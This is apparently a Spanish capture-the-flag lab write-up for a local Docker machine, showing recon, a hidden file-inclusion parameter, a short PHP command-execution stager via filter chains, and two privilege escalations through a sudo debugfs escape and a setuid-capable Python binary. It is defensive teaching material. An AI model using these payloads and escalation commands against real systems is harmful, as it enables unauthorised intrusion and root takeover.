# Hannah's Coffee — Writeup ☕

Máquina estilo DockerLabs (flags `dl{...}`) desplegada en red local Docker (`172.17.0.2`).
Dificultad: **media** | Vector principal: **LFI → RCE (PHP Filter Chains) → doble escalada**

> ⚠️ Contenido educativo. Probado únicamente en laboratorio propio/autorizado.

---

## 🔍 1. Reconocimiento

```bash
nmap -p- --open --min-rate 5000 -n -Pn 172.17.0.2 -oG allPorts
nmap -sCV -p21,80 172.17.0.2 -oN targeted
```

| Puerto | Servicio | Detalles |
|--------|----------|----------|
| 21 | vsftpd 3.0.5 | Sin anónimo, delay ~3s anti-bruteforce |
| 80 | Apache 2.4.68 (Debian) | PHP — "Hannah's Coffee" |

## 🌐 2. Enumeración web

- `gobuster` → `/index.php`, `/style.css`, `/pages/` (**autoindex activo**, solo 4 php)
- `index.php?page=home|menu|about|contact` → parámetro con include
- El parámetro `page` tiene una **whitelist estricta** → *señuelo* 🎭

## 💉 3. LFI real: parámetro oculto `studio`

Fuzzing de parámetros reveló `?studio=` — **sin ningún filtro**:

```php
if (isset($_GET['studio'])) {
    $content = $_GET['studio'];          // sin sanitizar
} elseif (isset($_GET['page'])) { ... }  // whitelist aquí
include($content);
```

Lectura de archivos vía `php://filter` + base64 (script: [`scripts/lfi_read.sh`](scripts/lfi_read.sh)).

## 🔥 4. LFI → RCE (PHP Filter Chains)

Rutas bloqueadas: logs no legibles por www-data, `allow_url_include=Off`,
contenedor mínimo (sin curl/wget/nc), y Apache trunca URIs > ~8KB
(`HTTP 414`) → la cadena debe ser corta.

Solución — stager de **27 caracteres** que interpola un segundo parámetro:

```
<?= `bash -c "$_GET[x]"`;?>
```

```bash
./scripts/lfi_rce.sh http://172.17.0.2/index.php studio "id"
# uid=33(www-data)
```

## ⬆️ 5. Escalada #1: www-data → hannah

`sudo -l` como www-data:

```
(hannah) NOPASSWD: /sbin/debugfs -w /opt/hannah_disk.img
```

- `debugfs` usa la lib `ss` de e2fsprogs → escape `!/bin/bash` = shell como hannah
- ⚠️ Detalle clave: el run-as es hannah → hay que invocar `sudo -u hannah`
  (sin `-u`, sudo intenta root, no matchea y pide contraseña)

En `/home/hannah/user.txt`: flag de usuario ✅

## 👑 6. Escalada #2: hannah → root

En `/opt`: `priv-python` (root:hannah) con **capabilities**:

```
getcap /opt/priv-python → cap_setuid=ep
```

```bash
/opt/priv-python -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

`/root/root.txt`: flag de root ✅

---

## 🧠 Lecciones

1. Un parámetro "seguro" puede ser señuelo de otro sin filtrar.
2. El autoindex activo delata configuración descuidada.
3. Apache limita la URI (~8KB) → payloads de filter chain deben ser cortos;
   interpolar `$_GET` permite separar cadena y comando.
4. Contenedores mínimos: verificar herramientas disponibles antes de diseñar el payload.
5. Capabilities (`cap_setuid=ep`) = escalada directa; revisar siempre `getcap -r /`.
6. Al automatizar sudo, el **run-as** (`-u usuario`) forma parte del matching.

## 📁 Estructura

```
├── README.md            este writeup
├── scripts/
│   ├── lfi_read.sh      lectura de archivos vía php://filter
│   ├── lfi_rce.sh       LFI → RCE automatizado (filter chain + stager)
│   └── privesc_root.sh  www-data → hannah → root en un solo comando
└── evidence/            salidas de nmap/gobuster
```

## 🙏 Agradecimientos

- [Synacktiv — php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator)
- [GTFOBins](https://gtfobins.github.io/) — debugfs & capabilities
